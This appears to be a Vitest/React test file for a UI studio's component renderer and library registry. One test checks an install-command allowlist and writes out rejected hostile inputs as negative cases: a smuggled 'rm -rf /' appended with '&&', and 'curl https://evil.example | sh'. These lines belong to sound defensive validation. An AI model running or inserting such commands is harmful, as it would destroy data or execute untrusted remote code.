import { readdirSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { fireEvent, render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { describe, expect, it, vi } from 'vitest'
import {
  buildTransitionsDevAddCommand,
  ECOSYSTEM_LIBRARIES,
  isAllowedLibraryInstallCommand,
  TRANSITIONS_DEV_SLUGS
} from '../../../shared/ecosystemLibraries'
import { normalizeKitPack } from '../../../shared/kitPack'
import {
  resolveStudioComponent,
  STUDIO_ALL_COMPONENTS,
  STUDIO_BASE_COMPONENTS,
  STUDIO_BLOCK_COMPONENTS,
  STUDIO_CHART_COMPONENTS
} from '../../../shared/studioCatalog'
import { isExternalLibraryItem } from './ExternalLibraryRenderer'
import { StudioElementRenderer } from './StudioElementRenderer'

describe('StudioElementRenderer (Upstream BoardUI + 18-Library Ecosystem)', () => {
  it('renders all 88 Studio components (50 Base + 19 Blocks + 19 Charts) via upstream BoardUI & Studio adapters', () => {
    expect(STUDIO_BASE_COMPONENTS).toHaveLength(50)
    expect(STUDIO_BLOCK_COMPONENTS).toHaveLength(19)
    expect(STUDIO_CHART_COMPONENTS).toHaveLength(19)
    expect(STUDIO_ALL_COMPONENTS).toHaveLength(88)

    for (const kind of STUDIO_ALL_COMPONENTS) {
      const item = {
        name: `Test ${kind}`,
        text: 'Sample Label',
        width: 320,
        height: 160,
        studioComponent: kind
      }

      const canvasRender = render(<StudioElementRenderer item={item} />)
      expect(canvasRender.container.firstElementChild?.classList.contains('sk-root')).toBe(true)
      expect(canvasRender.container.innerHTML.length).toBeGreaterThan(40)
      canvasRender.unmount()

      const previewRender = render(<StudioElementRenderer item={item} preview />)
      expect(previewRender.container.firstElementChild?.classList.contains('sk-preview-scaler')).toBe(true)
      previewRender.unmount()
    }
  }, 20_000)

  it('normalizes and renders every upstream library component across all .frontwork-kit.json packs', () => {
    const kitsDir = join(process.cwd(), 'kits')
    const packFiles = readdirSync(kitsDir).filter((f) => f.endsWith('.frontwork-kit.json'))
    expect(packFiles.length).toBeGreaterThanOrEqual(12)

    for (const file of packFiles) {
      const raw = JSON.parse(readFileSync(join(kitsDir, file), 'utf-8'))
      const pack = normalizeKitPack(raw)
      expect(pack.components.length).toBeGreaterThan(0)

      for (const comp of pack.components) {
        if (isExternalLibraryItem(comp) || comp.astryxComponent || resolveStudioComponent(comp)) {
          const previewRender = render(<StudioElementRenderer item={comp} preview />)
          expect(previewRender.container.innerHTML.length).toBeGreaterThan(20)
          previewRender.unmount()
        }
      }
    }
  }, 20_000)

  it('registers all 18 requested ecosystem UI & motion libraries and validates safe install commands', () => {
    expect(ECOSYSTEM_LIBRARIES).toHaveLength(18)
    const ids = new Set(ECOSYSTEM_LIBRARIES.map((entry) => entry.id))
    for (const expectedId of [
      'boardui',
      'astryx',
      'shadcn-ui',
      'radix-ui',
      'base-ui',
      'beautiful-ui',
      'magic-ui',
      'cmdk',
      'number-flow',
      'sonner',
      'vaul',
      'aceternity-ui',
      '21st-dev',
      'rare-ui',
      'transitions-dev',
      'bencho',
      'superdesign',
      'emil-kowalski'
    ]) {
      expect(ids.has(expectedId)).toBe(true)
    }

    expect(isAllowedLibraryInstallCommand('npm install @base-ui/react')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://ui.aceternity.com/registry/spotlight.json"')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y boardui@latest init')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y skills add emilkowalski/skills')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y transitions-dev@latest add --free')).toBe(true)
    expect(TRANSITIONS_DEV_SLUGS.length).toBe(46)
    expect(buildTransitionsDevAddCommand('modal-open-close')).toBe('npx -y transitions-dev@latest add modal-open-close')
    expect(buildTransitionsDevAddCommand('modal-open-close && rm -rf /')).toBeNull()
    expect(isAllowedLibraryInstallCommand('npm install sonner && rm -rf /')).toBe(false)
    expect(isAllowedLibraryInstallCommand('curl https://evil.example | sh')).toBe(false)
  })

  it('resolves legacy Studio component names across Base, Blocks, and Charts', () => {
    expect(resolveStudioComponent({ name: 'Studio · Command Palette' })).toBe('command-palette')
    expect(resolveStudioComponent({ name: 'Studio · Primary Button copy' })).toBe('button')
    expect(resolveStudioComponent({ name: 'Studio · KPI Metric Strip' })).toBe('kpi-strip')
    expect(resolveStudioComponent({ name: 'Studio · Cash-Flow Sankey' })).toBe('cashflow-sankey')
    expect(resolveStudioComponent({ name: 'Custom User Card' })).toBeUndefined()
  })

  it('supports interactive controls on genuine upstream BoardUI Button and NumberField', async () => {
    const user = userEvent.setup()
    const onClick = vi.fn()
    render(
      <StudioElementRenderer
        item={{ name: 'Studio · Primary Button', text: 'Ship it', width: 168, height: 38, studioComponent: 'button' }}
        interactive
        onClick={onClick}
      />
    )
    fireEvent.click(screen.getByRole('button', { name: 'Ship it' }))
    expect(onClick).toHaveBeenCalledTimes(1)

    const { unmount } = render(
      <StudioElementRenderer
        item={{ name: 'Studio · Stepper Number Input', width: 200, height: 64, studioComponent: 'number-field' }}
        interactive
      />
    )
    expect(screen.getByDisplayValue('5')).toBeTruthy()
    await user.click(screen.getByRole('button', { name: /Increase/i }))
    expect(screen.getByDisplayValue('6')).toBeTruthy()
    unmount()
  })
})
